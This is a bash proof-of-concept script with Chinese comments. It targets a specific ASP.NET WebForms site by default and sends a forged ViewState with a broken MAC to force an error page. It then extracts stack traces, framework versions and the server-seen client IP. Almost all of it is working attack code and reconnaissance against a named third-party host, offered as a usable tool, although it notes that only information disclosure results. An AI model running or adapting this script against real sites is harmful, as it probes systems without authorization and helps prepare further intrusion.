#!/usr/bin/env bash
# ASP.NET WebForms ViewState 篡改 → 500 YSOD 泄露调用栈/框架版本/服务端所见客户端IP
# 前置：目标为 WebForms 页面、可达、无需任何凭据；只读 GET + 单发 POST。
# 用法: bash aspnet_viewstate_500_ysod_leak.sh [https://TARGET] [/Page/V2/Index.aspx]
set -u
T="${1:-https://vip.eudemons.com}"
P="${2:-/Page/V2/Index.aspx}"
T="${T%/}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
OUT="./vs_500_$$"; mkdir -p "$OUT"

echo '== 0) 指纹头 =='
curl -sS -k -o /dev/null -D - -A "$UA" "$T$P" \
  | grep -iE '^(HTTP/|server:|x-aspnet|x-powered-by|x-aspnetmvc)' || true

echo
echo '== 1) 取合法 ViewState / ViewStateGenerator =='
curl -sS -k -A "$UA" -c "$OUT/ck.txt" "$T$P" -o "$OUT/login.html"
echo "login.html size: $(wc -c < "$OUT/login.html")B"
VS=$(grep -o '__VIEWSTATE[^>]*value="[^"]*"' "$OUT/login.html" | head -1 | sed 's/.*value="//;s/"$//')
VG=$(grep -o '__VIEWSTATEGENERATOR[^>]*value="[^"]*"' "$OUT/login.html" | head -1 | sed 's/.*value="//;s/"$//')
if [ -z "${VS:-}" ]; then
  echo '[!] 页面无 __VIEWSTATE —— 不是 WebForms，改用 MVC 异常触发器（见 kb id=530）'
  exit 1
fi
echo "VIEWSTATE len=${#VS}  GENERATOR=${VG:-<none>}"

# 伪造状态：保留 base64 外形、破坏 MAC
BAD='AAAAwzeWi88Xh6KjBuqm4k/AStM6oiqC50B0MMwg8drpZQa4XqJcZ60IUnfkzmEqMxBWf7cJvYuCnyFbu4evT8SrQyBEEjT1XOdhFqrwgfA='

echo
echo '== 2) POST 伪造 __VIEWSTATE =='
code=$(curl -sS -k -o "$OUT/resp.html" -w '%{http_code}' -D "$OUT/hdr.txt" \
  -A "$UA" -b "$OUT/ck.txt" "$T$P" \
  --data-urlencode "__VIEWSTATE=$BAD" \
  --data-urlencode "__VIEWSTATEGENERATOR=${VG:-}" \
  --data-urlencode "txtUserName=abc" \
  --data-urlencode "txtPassword=def" \
  --data-urlencode "vcode=1234")
echo "HTTP $code  size $(wc -c < "$OUT/resp.html")B"
grep -iE '^(x-aspnet|x-powered-by)' "$OUT/hdr.txt" || true

echo
echo '== 3) 关键回显 =='
grep -aoE 'Validation of viewstate MAC failed|Client IP: [0-9.]+|Port: [0-9]+|Path: [^ ]+|System\.Web\.UI\.ViewStateException[^<]*|ObjectStateFormatter\.Deserialize[^<]*|LoadPageStateFromPersistenceMedium[^<]*|\[HttpException[^]]*\]|Microsoft \.NET Framework 版本:[0-9.]+|ASP\.NET 版本:[0-9.]+' \
  "$OUT/resp.html" | sort -u | head -n 40

echo
echo '判据: HTTP 500 + body 含 "Validation of viewstate MAC failed" + ViewStateException(Client IP/Port/Path)'
echo '      + System.Web.UI.* 调用栈 + "ASP.NET 版本:x.y.z" 即信息泄露成立。'
echo '注意: MAC 校验仍在 => 仅信息泄露，不能做 ViewState 反序列化。'
echo "原始响应: $OUT/resp.html"